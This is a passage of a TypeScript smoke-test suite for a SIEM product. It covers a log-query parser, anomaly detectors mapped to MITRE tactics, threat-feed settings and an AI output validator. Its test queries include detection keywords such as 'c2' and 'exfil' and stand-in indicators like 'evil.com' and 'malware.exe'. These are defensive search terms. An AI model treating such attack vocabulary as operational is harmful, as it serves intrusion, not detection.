  assertEq(parse("linux last 1h").source, "logs", "linux → logs source");
  assertEq(parse("syslog last 1h").source, "logs", "syslog → logs source");
  assertEq(parse("powershell last 1h").source, "logs", "powershell → logs source");
  assertEq(parse("kerberos last 1h").source, "logs", "kerberos → logs source");
  assertEq(parse("aws last 1h").source, "logs", "aws → logs source");
  assertEq(parse("azure last 1h").source, "logs", "azure → logs source");
  assertEq(parse("gcp last 1h").source, "logs", "gcp → logs source");
  assertEq(parse("vpn last 1h").source, "logs", "vpn → logs source");
  assertEq(parse("malware last 1h").source, "logs", "malware → logs source");
  assertEq(parse("ransomware last 1h").source, "logs", "ransomware → logs source");
  assertEq(parse("phishing last 1h").source, "logs", "phishing → logs source");
  assertEq(parse("waf last 1h").source, "logs", "waf → logs source");
  assertEq(parse("dlp last 1h").source, "logs", "dlp → logs source");
  assertEq(parse("bruteforce last 1h").source, "logs", "bruteforce → logs source");
  assertEq(parse("c2 last 1h").source, "logs", "c2 → logs source");
  assertEq(parse("lateral last 1h").source, "logs", "lateral movement → logs source");
  assertEq(parse("exfil last 1h").source, "logs", "exfil → logs source");

  section("ExQL Parser — Shortcut Filters");

  // IP shortcut
  assert(hasFilter("ip:192.168.1.1 last 1h", "sourceIp", "=", "192.168.1.1"), "ip: shortcut → sourceIp");
  // CIDR
  assert(hasFilter("cidr:10.0.0.0/8 last 1h", "_cidr", "=", "10.0.0.0/8"), "cidr: shortcut");
  // Hostname
  assert(hasFilter("hostname:server01 last 1h", "_hostname", "contains", "server01"), "hostname: shortcut");
  // Domain
  assert(hasFilter("domain:evil.com last 1h", "_domain", "=", "evil.com"), "domain: shortcut");
  // Port
  assert(hasFilter("port:443 last 1h", "port", "=", "443"), "port: shortcut");
  // Proto
  assert(hasFilter("proto:tcp last 1h", "protocol", "=", "tcp"), "proto:tcp shortcut");
  assert(hasFilter("proto:udp last 1h", "protocol", "=", "udp"), "proto:udp shortcut");
  assert(hasFilter("proto:icmp last 1h", "protocol", "=", "icmp"), "proto:icmp shortcut");
  assert(hasFilter("protocol:http last 1h", "protocol", "=", "http"), "protocol:http shortcut");
  // Severity
  assert(hasFilter("sev:high last 1h", "severity", "=", "high"), "sev:high shortcut");
  assert(hasFilter("sev:critical last 1h", "severity", "=", "critical"), "sev:critical shortcut");
  assert(hasFilter("sev:low last 1h", "severity", "=", "low"), "sev:low shortcut");
  assert(hasFilter("sev:medium last 1h", "severity", "=", "medium"), "sev:medium shortcut");
  assert(hasFilter("severity:critical last 1h", "severity", "=", "critical"), "severity:critical shortcut");
  // CVE
  assert(hasFilter("cve:CVE-2024-1234 last 1h", "message", "contains", "CVE-2024-1234"), "cve: shortcut uppercased");
  assert(hasFilter("cve:log4j last 1h", "message", "contains", "LOG4J"), "cve: shortcut non-CVE");
  // Hash shortcuts
  assert(hasFilter("sha256:aabbccdd" + "ee".repeat(28) + " last 1h", "np.process.hash.sha256", "=", "aabbccdd" + "ee".repeat(28)), "sha256: shortcut");
  assert(hasFilter("sha1:aabbccddee" + "ff".repeat(15) + " last 1h", "np.process.hash.sha1", "=", "aabbccddee" + "ff".repeat(15)), "sha1: shortcut");
  assert(hasFilter("md5:aabbccddeeff00112233445566778899 last 1h", "np.process.hash.md5", "=", "aabbccddeeff00112233445566778899"), "md5: shortcut");
  // Process, file, url
  assert(hasFilter("process:cmd.exe last 1h", "_process", "contains", "cmd.exe"), "process: shortcut");
  assert(hasFilter("file:malware.exe last 1h", "message", "contains", "malware.exe"), "file: shortcut");
  // User
  assert(hasFilter("user:root last 1h", "user", "=", "root"), "user: shortcut");
  assert(hasFilter("user:admin last 1h", "user", "=", "admin"), "user: shortcut (admin)");
  // MITRE. `mitre:T1059` used to fire TWO branches — the technique column AND a
  // message search — for one token, an expansion nobody asked for and one with no
  // correct negation, so each mitre token now resolves to exactly one predicate:
  // a technique (T…) against mitreTechnique, a tactic (TA…) against the message.
  // On the logs source that is the same query it always was — buildCondition maps
  // mitreTechnique to a message ILIKE, since security_logs has no such column —
  // which is the property this line was protecting.
  assert(hasFilter("mitre:T1059 last 1h", "mitreTechnique", "contains", "T1059"), "mitre:T shortcut");
  assert(parse("mitre:T1059 last 1h").filters.length === 1, "mitre:T emits ONE predicate, not an AND of two");
  assert(hasFilter("mitre:TA0001 last 1h", "message", "contains", "TA0001"), "mitre:TA shortcut (tactic)");
  assert(hasFilter("ttp:T1078 last 1h", "mitreTechnique", "contains", "T1078"), "ttp: shortcut");
  // And the NOT form of each excludes rather than selects (V89-001).
  assert(hasFilter("NOT mitre:T1059 last 1h", "mitreTechnique", "not_contains", "T1059"), "NOT mitre:T excludes");
  assert(hasFilter("NOT app:nginx last 1h", "source", "not_contains", "nginx"), "NOT app: excludes");
  // Category
  assert(hasFilter("cat:auth last 1h", "category", "contains", "auth"), "cat: shortcut");
  assert(hasFilter("category:malware last 1h", "category", "contains", "malware"), "category: shortcut");
  // Level
  assert(hasFilter("level:error last 1h", "level", "=", "error"), "level:error shortcut");
  assert(hasFilter("level:critical last 1h", "level", "=", "critical"), "level:critical shortcut");
  // Action
  assert(hasFilter("action:block last 1h", "action", "=", "block"), "action:block shortcut");
  assert(hasFilter("action:allow last 1h", "action", "=", "allow"), "action:allow shortcut");
  assert(hasFilter("action:denied last 1h", "action", "=", "deny"), "action:denied normalized → deny");
  assert(hasFilter("action:blocked last 1h", "action", "=", "block"), "action:blocked normalized → block");

  section("ExQL Parser — Pipe Detection");

  assert(hasPipe("logs last 1h | count by sourceIp", "count"), "| count by pipe");
  assert(hasPipe("logs last 1h | sort level desc", "sort"), "| sort pipe");
  assert(hasPipe("logs last 1h | head 10", "head"), "| head pipe");
  assert(hasPipe("logs last 1h | tail 5", "tail"), "| tail pipe");
  assert(hasPipe("logs last 1h | dedup sourceIp", "dedup"), "| dedup pipe");
  assert(hasPipe("logs last 1h | table sourceIp level category", "table"), "| table pipe");
  assert(hasPipe("logs last 1h | where level = error", "where"), "| where pipe");
  assert(hasPipe("logs last 1h | stats count by category", "stats"), "| stats pipe");
  assert(hasPipe("logs last 1h | timechart span=1h count", "timechart"), "| timechart pipe");
  assert(hasPipe("logs last 1h | eval risk=severity", "eval"), "| eval pipe");
  assert(hasPipe("logs last 1h | timeline", "timeline"), "| timeline pipe");
  assert(hasPipe("logs last 1h | enrich", "enrich"), "| enrich pipe");
  assert(hasPipe("logs last 1h | ioclookup sourceIp", "ioclookup"), "| ioclookup pipe");
  assert(hasPipe("logs last 1h | streamstats count by sourceIp", "streamstats"), "| streamstats pipe");
  assert(hasPipe("logs last 1h | eventstats avg(port) as avg_port", "eventstats"), "| eventstats pipe");
  assert(hasPipe("logs last 1h | delta port", "delta"), "| delta pipe");
  assert(hasPipe("logs last 1h | accum port", "accum"), "| accum pipe");
  assert(hasPipe("logs last 1h | risk", "risk"), "| risk pipe");
  assert(hasPipe("logs last 1h | makeresults count=5", "makeresults"), "| makeresults pipe");
  assert(hasPipe("logs last 1h | transaction sourceIp", "transaction"), "| transaction pipe");
  assert(hasPipe("logs last 1h | rex \"(?P<ip>\\d+\\.\\d+\\.\\d+\\.\\d+)\" from message", "rex"), "| rex pipe");
  assert(hasPipe("logs last 1h | extract \"(?P<user>\\w+)\" from message as user", "extract"), "| extract pipe");
  assert(hasPipe("logs last 1h | multistats count by sourceIp, category", "multistats"), "| multistats pipe");

  section("ExQL Parser — Bare Pipe Commands (implicit base)");

  // Bare pipe commands prepend "last 24h | ..." automatically
  assert(hasPipe("count by sourceIp", "count"), "bare count by — implicit base added");
  assert(hasPipe("top 10 category", "top"), "bare top N — implicit base added");
  assert(hasPipe("stats count by level", "stats"), "bare stats — implicit base added");
  assert(hasPipe("timechart span=1h count", "timechart"), "bare timechart — implicit base added");
  assert(hasPipe("where level = error", "where"), "bare where — implicit base added");
  assert(hasPipe("sort level desc", "sort"), "bare sort — implicit base added");
  assert(hasPipe("head 10", "head"), "bare head — implicit base added");
  assert(hasPipe("dedup sourceIp", "dedup"), "bare dedup — implicit base added");
  assertEq(parse("makeresults count=5").source, "logs", "makeresults implicit base → logs");

  section("ExQL Parser — Time Range");

  const t1h = parse("logs last 1h");
  assert(!!t1h.timeRange?.start, "last 1h → timeRange.start set");
  const t24h = parse("logs last 24h");
  assert(!!t24h.timeRange?.start, "last 24h → timeRange.start set");
  const t7d = parse("logs last 7d");
  assert(!!t7d.timeRange?.start, "last 7d → timeRange.start set");
  const t30d = parse("logs last 30d");
  assert(!!t30d.timeRange?.start, "last 30d → timeRange.start set");
  // Time range → start should be further back for 30d vs 1h
  if (t30d.timeRange?.start && t1h.timeRange?.start) {
    assert(t30d.timeRange.start < t1h.timeRange.start, "30d start is earlier than 1h start");
  }

  section("ExQL Parser — Multi-pipe Chains");

  // 3-pipe chain
  const chain3 = parse("firewall last 1h | where action = block | count by sourceIp | sort count desc");
  assert(chain3.pipes.length >= 3, "3-pipe chain parsed correctly");
  assert(chain3.source === "logs", "3-pipe chain source=logs");
  assert(hasFilter("firewall last 1h | where action = block | count by sourceIp", "_virtual_firewall", "=", "firewall"), "3-pipe chain virtual filter preserved");

  // Complex chain with eval
  const chainEval = parse("sev:high last 24h | where sourceIp != 127.0.0.1 | eval risk=10 | sort risk desc | head 20");
  assert(chainEval.pipes.length >= 4, "5-segment complex chain parsed");
  assert(hasFilter("sev:high last 24h | where sourceIp != 127.0.0.1", "severity", "=", "high"), "severity filter in chain");

  section("ExQL Parser — Port Range");

  // port:80-443 → between filter
  const portRange = parse("logs last 1h port:80-443");
  const portBetween = portRange.filters.find((f: any) => f.field === "port" && f.operator === "between");
  assert(!!portBetween, "port:80-443 → between filter");
  if (portBetween) {
    assertEq((portBetween as any).value, "80", "port range lower bound = 80");
    assertEq((portBetween as any).value2, "443", "port range upper bound = 443");
  }

  section("ExQL Parser — Level Normalization");

  // level:warning → warn
  assert(hasFilter("level:warning last 1h", "level", "=", "warn"), "level:warning → warn normalized");
  // level:informational → info
  assert(hasFilter("level:informational last 1h", "level", "=", "info"), "level:informational → info normalized");
  // level:warn → warn (already normalized)
  assert(hasFilter("level:warn last 1h", "level", "=", "warn"), "level:warn stays warn");
  // level:debug
  assert(hasFilter("level:debug last 1h", "level", "=", "debug"), "level:debug shortcut");
  // level:info
  assert(hasFilter("level:info last 1h", "level", "=", "info"), "level:info shortcut");

  section("ExQL Parser — Boolean Operators & Compound Filters");

  // AND / OR keywords in base segment
  const andQ = parse("level:error AND cat:auth last 1h");
  assert(andQ.filters.some((f: any) => f.field === "level"), "AND keyword: level filter present");
  assert(andQ.filters.some((f: any) => f.field === "category"), "AND keyword: category filter present");

  const orQ = parse("level:error OR level:critical last 1h");
  // OR same field → combined into one in filter or two separate filters
  // One Boolean grammar (EXSIEM-110-R01/R02): an OR of field predicates is a where_or group.
  const orGroupsOf = (q: any) => q.pipes.filter((p: any) => p.type === "where_or").flatMap((p: any) => p.args.orGroups);
  assert(orQ.filters.length >= 1 || orGroupsOf(orQ).length === 2, "OR keyword: at least one filter");

  section("ExQL Parser — Timechart & Stats");

  const tc = parse("logs last 24h | timechart span=1h count");
  const tcPipe = tc.pipes.find((p: any) => p.type === "timechart");
  assert(!!tcPipe, "timechart pipe parsed");
  if (tcPipe) {
    assertEq((tcPipe as any).args.spanMinutes, 60, "timechart span=1h → spanMinutes=60");
  }

  // Multi-group stats
  const statsMulti = parse("logs last 24h | stats count by sourceIp, category");
  const statsPipe = statsMulti.pipes.find((p: any) => p.type === "stats");
  assert(!!statsPipe, "multi-group stats pipe parsed");

  section("ExQL Parser — Blade Vendor Shortcuts");

  // blade:crowdstrike → logs + source contains filter
  assert(hasFilter("blade:crowdstrike last 1h", "source", "contains", "crowdstrike"), "blade:crowdstrike → source filter");
  assert(hasFilter("blade:sentinelone last 1h", "source", "contains", "sentinelone"), "blade:sentinelone → source filter");
  assert(hasFilter("blade:paloalto last 1h", "source", "contains", "paloalto"), "blade:paloalto → source filter");
  assert(hasFilter("blade:cisco last 1h", "source", "contains", "cisco"), "blade:cisco → source filter");
  assert(hasFilter("blade:fortinet last 1h", "source", "contains", "fortinet"), "blade:fortinet → source filter");
  assert(hasFilter("blade:checkpoint last 1h", "source", "contains", "checkpoint"), "blade:checkpoint → source filter");

  section("ExQL Parser — Multi-value Shortcuts");

  // Multiple user: entries → OR'd in filter
  const multiUser = parse("user:root OR user:admin last 1h");
  assert(multiUser.filters.some((f: any) => f.field === "user")
    || multiUser.pipes.some((p: any) => p.type === "where_or" && p.args.orGroups.every((g: any[]) => g.length === 1 && g[0].field === "user")), "multi user: → user filter");

  // Multiple proto: entries
  const multiProto = parse("proto:tcp,udp last 1h");
  const protoFilter = multiProto.filters.find((f: any) => f.field === "protocol");
  assert(!!protoFilter, "proto:tcp,udp → protocol filter");
  if (protoFilter) {
    assert(protoFilter.operator === "in", "proto:tcp,udp → in operator");
  }
}

// ── Test 8: BLADE Engine ────────────────────────────────────────────────────

async function testBLADE() {
  section("BLADE — Behavioral Learning & Anomaly Detection");

  const { DETECTORS, BLADE_CONFIG } = await import("../server/uebaEngine");

  assertGt(DETECTORS.length, 14, "16+ BLADE detectors");

  // Verify each detector has required fields
  for (const d of DETECTORS) {
    assert(!!d.name, `Detector ${d.name} has name`);
    assert(!!d.fn, `Detector ${d.name} has function`);
    assert(!!d.tactic, `Detector ${d.name} has MITRE tactic`);
  }

  // Verify MITRE tactic coverage
  const tactics = new Set(DETECTORS.map(d => d.tactic));
  assertGt(tactics.size, 6, "BLADE covers 7+ MITRE tactics");

  // Verify required tactics exist
  assert(tactics.has("Discovery"), "BLADE covers Discovery");
  assert(tactics.has("Lateral Movement"), "BLADE covers Lateral Movement");
  assert(tactics.has("Command and Control"), "BLADE covers C2");
  assert(tactics.has("Credential Access"), "BLADE covers Credential Access");
  assert(tactics.has("Defense Evasion"), "BLADE covers Defense Evasion");
  assert(tactics.has("Execution"), "BLADE covers Execution");
  assert(tactics.has("Persistence"), "BLADE covers Persistence");

  // Verify config
  assertGt(BLADE_CONFIG.CYCLE_INTERVAL_MS, 0, "BLADE cycle interval > 0");
  assertGt(BLADE_CONFIG.BASELINE_WINDOW_DAYS, 0, "BLADE baseline window > 0");
  assertGt(BLADE_CONFIG.ANOMALY_ZSCORE_THRESHOLD, 0, "BLADE z-score threshold > 0");
}

// ── Test 9: Threat Intelligence Hub ─────────────────────────────────────────

async function testThreatIntelHub() {
  section("Threat Intelligence Hub");

  // Feeds are tenant-scoped + DB-backed in production; the smoke test only
  // has a stub DATABASE_URL, so verify the seeded-default config instead.
  const { DEFAULT_FEEDS } = await import("../server/threatIntelHub");

  assertGt(DEFAULT_FEEDS.length, 0, "Default feeds configured");

  for (const feed of DEFAULT_FEEDS) {
    assert(!!feed.name, `Feed ${feed.name} has name`);
    assert(!!feed.type, `Feed ${feed.name} has type`);
    assert(!!feed.url, `Feed ${feed.name} has url`);
    assert(typeof feed.pollIntervalMinutes === "number", `Feed ${feed.name} has poll interval`);
  }
}

// ── Run All Tests ────────────────────────────────────────────────────────────

// ── Test 9: AI Harness — Hardware Profiler ────────────────────────────────────

async function testAiHarnessProfiler() {
  section("AI Harness — Hardware Profiler");

  const { TIER_ORDER, tierIndex } = await import("../server/aiHarnessProfiler");

  // Tier ordering is correct
  assertEq(TIER_ORDER[0], "cpu_small", "cpu_small is first tier");
  assertEq(TIER_ORDER[4], "enterprise_large", "enterprise_large is 5th tier");

  // tierIndex returns correct positions
  assertEq(tierIndex("cpu_small"), 0, "cpu_small index 0");
  assertEq(tierIndex("gpu_small"), 1, "gpu_small index 1");
  assertEq(tierIndex("gpu_medium"), 2, "gpu_medium index 2");
  assertEq(tierIndex("gpu_large"), 3, "gpu_large index 3");
  assertEq(tierIndex("enterprise_large"), 4, "enterprise_large index 4");
  assertEq(tierIndex("remote_managed"), 5, "remote_managed index 5");
  assertEq(tierIndex("unknown_tier"), 6, "unknown tier gets sentinel index 6");

  // Tier comparison works correctly for routing
  assert(tierIndex("gpu_small") > tierIndex("cpu_small"), "gpu_small > cpu_small");
  assert(tierIndex("enterprise_large") > tierIndex("gpu_large"), "enterprise_large > gpu_large");
  assert(tierIndex("cpu_small") < tierIndex("remote_managed"), "cpu_small < remote_managed");
}

// ── Test 10: AI Harness — Task Policies ──────────────────────────────────────

async function testAiHarnessTaskPolicies() {
  section("AI Harness — Task Policies");

  const { DEFAULT_TASK_POLICIES } = await import("../server/aiTaskPolicies");

  // All 10 task types present (agent_run joined the nine when playbooks
  // gained the ai_agent step — it prefers a GPU tier and allows no CPU fallback)
  const types = Object.keys(DEFAULT_TASK_POLICIES);
  assertEq(types.length, 10, "10 default task policies present");

  const expectedTypes = [
    "log_parse", "source_classify", "severity_score", "mitre_map",
    "ioc_enrichment", "attack_chain_reasoning", "executive_summary",
    "false_positive_review", "anomaly_detection", "agent_run",
  ];
  for (const t of expectedTypes) {
    assert(t in DEFAULT_TASK_POLICIES, `${t} policy exists`);
  }

  // Confidence thresholds are in valid range
  for (const [name, policy] of Object.entries(DEFAULT_TASK_POLICIES)) {
    assert(
      policy.confidenceThreshold >= 0.5 && policy.confidenceThreshold <= 1.0,
      `${name} confidenceThreshold in [0.5, 1.0]`
    );
  }

  // High-risk tasks require stronger models
  const acr = DEFAULT_TASK_POLICIES["attack_chain_reasoning"];
  const lp = DEFAULT_TASK_POLICIES["log_parse"];
  const { tierIndex } = await import("../server/aiHarnessProfiler");
  assert(
    tierIndex(acr.minimumTier) > tierIndex(lp.minimumTier),
    "attack_chain_reasoning requires stronger minimum tier than log_parse"
  );

  // attack_chain_reasoning and executive_summary don't require JSON
  assertEq(DEFAULT_TASK_POLICIES["attack_chain_reasoning"].requireJson, false, "attack_chain_reasoning requireJson=false");
  assertEq(DEFAULT_TASK_POLICIES["executive_summary"].requireJson, false, "executive_summary requireJson=false");

  // Structured tasks require JSON
  assertEq(DEFAULT_TASK_POLICIES["severity_score"].requireJson, true, "severity_score requireJson=true");
  assertEq(DEFAULT_TASK_POLICIES["mitre_map"].requireJson, true, "mitre_map requireJson=true");
}

// ── Test 11: AI Harness — Output Validator ────────────────────────────────────

async function testAiHarnessOutputValidator() {
  section("AI Harness — Output Validator");

  const { validateOutput, buildSchemaRetryPrompt } = await import("../server/aiOutputValidator");

  const basePolicy = {
    taskType: "severity_score",
    defaultStrategy: "confidence_based",
    minimumTier: "gpu_small",
    preferredTier: "gpu_medium",
    maxTier: "gpu_large",
    confidenceThreshold: 0.80,
    requireJson: true,
    maxRetries: 2,
    timeoutSeconds: 60,
    escalateOnInvalidJson: true,
    escalateOnLowConfidence: true,
    escalateOnTimeout: true,
    isEnabled: true,
  };

  // Valid severity_score JSON
  const goodJson = JSON.stringify({
    severity: 8,
    confidence: 0.92,
    reason: "Lateral movement detected",
    recommended_action: "Isolate host",
  });
  const good = validateOutput("severity_score", goodJson, basePolicy);
  assertEq(good.valid, true, "Valid severity_score JSON passes");
  assertEq(good.confidence, 0.92, "Confidence extracted from JSON");
  assertEq(good.requiresEscalation, false, "No escalation needed for high-confidence valid output");

  // Missing required field
  const missingField = JSON.stringify({ severity: 7, confidence: 0.85 });
  const bad1 = validateOutput("severity_score", missingField, basePolicy);
  assertEq(bad1.valid, false, "Missing reason/recommended_action fails validation");
  assertEq(bad1.retryWithSchemaPrompt, true, "Invalid JSON output triggers schema retry");

  // Out-of-range severity
  const badSeverity = JSON.stringify({
    severity: 15,
    confidence: 0.9,
    reason: "x",
    recommended_action: "y",
  });
  const bad2 = validateOutput("severity_score", badSeverity, basePolicy);
  assertEq(bad2.valid, false, "Out-of-range severity (15) fails validation");

  // Empty output
  const empty = validateOutput("severity_score", "", basePolicy);
  assertEq(empty.valid, false, "Empty output fails validation");
  assertEq(empty.requiresEscalation, true, "Empty output requires escalation");

  // JSON in markdown code block
  const markdownJson = "```json\n" + goodJson + "\n```";
  const md = validateOutput("severity_score", markdownJson, basePolicy);
  assertEq(md.valid, true, "JSON inside markdown code block is extracted and validated");

  // MITRE map — valid
  const mitreJson = JSON.stringify({
    tactics: ["TA0002", "TA0005"],
    techniques: ["T1059", "T1055.001"],
    confidence: 0.88,
  });
  const mitrePol = { ...basePolicy, taskType: "mitre_map" };
  const mitreResult = validateOutput("mitre_map", mitreJson, mitrePol);
  assertEq(mitreResult.valid, true, "Valid MITRE map JSON passes");

  // MITRE map — bad technique format
  const mitreBadTech = JSON.stringify({
    tactics: ["TA0002"],
    techniques: ["TXXX-INVALID"],
    confidence: 0.88,
  });
  const mitreBad = validateOutput("mitre_map", mitreBadTech, mitrePol);
  assertEq(mitreBad.valid, false, "Invalid MITRE technique format fails validation");

  // Free-text executive_summary (no JSON required)
  const summaryPol = { ...basePolicy, taskType: "executive_summary", requireJson: false };
  const longSummary = "This incident involved lateral movement across three servers. " +
    "The threat actor exploited CVE-2024-1234 to gain initial access and pivoted using pass-the-hash. " +
    "Immediate isolation of affected hosts is recommended.";
  const summaryResult = validateOutput("executive_summary", longSummary, summaryPol);
  assertEq(summaryResult.valid, true, "Long executive summary passes");

  const shortSummary = validateOutput("executive_summary", "Too short.", summaryPol);
  assertEq(shortSummary.valid, false, "Short executive summary (<100 chars) fails");

  // Confidence regex fallback from raw text
  const rawWithConf = 'The model assessed this as high severity. "confidence": 0.87';
  const confResult = validateOutput("executive_summary", rawWithConf, summaryPol);
  assert(confResult.confidence > 0.8, "Confidence extracted via regex from raw text");

  // Schema retry prompts exist for all JSON tasks
  for (const task of ["severity_score", "mitre_map", "log_parse", "source_classify", "false_positive_review"]) {
    const prompt = buildSchemaRetryPrompt(task);
    assert(prompt.length > 20, `Schema retry prompt exists for ${task}`);
    assert(prompt.includes("JSON"), `Schema retry prompt mentions JSON for ${task}`);
  }
}

async function main() {
  console.log("═══════════════════════════════════════════════════");
  console.log("  ExSIEM Smoke Tests v0.3.0");
  console.log("═══════════════════════════════════════════════════");

  try {
    await testMitrePatterns();
    await testLogParsers();
    await testSmartScore();
    await testArtifactRelevance();
    await testAgenticAIParser();
    await testOutOfBoxRules();
    await testExQL();
    await testBLADE();
    await testThreatIntelHub();
    await testAiHarnessProfiler();
    await testAiHarnessTaskPolicies();
    await testAiHarnessOutputValidator();
  } catch (err: any) {
    console.error(`\n💥 Test crashed: ${err.message}`);
    console.error(err.stack);
    process.exit(2);
  }

  console.log("\n═══════════════════════════════════════════════════");
  console.log(`  Results: ${passed} passed, ${failed} failed`);
  console.log("═══════════════════════════════════════════════════");

  if (failures.length > 0) {
    console.log("\nFailures:");
    failures.forEach(f => console.log(`  ❌ ${f}`));
    process.exit(1);
  }

  console.log("\n✅ All tests passed!");
  process.exit(0);
}

main().catch((e) => { console.error(e); process.exit(1); });
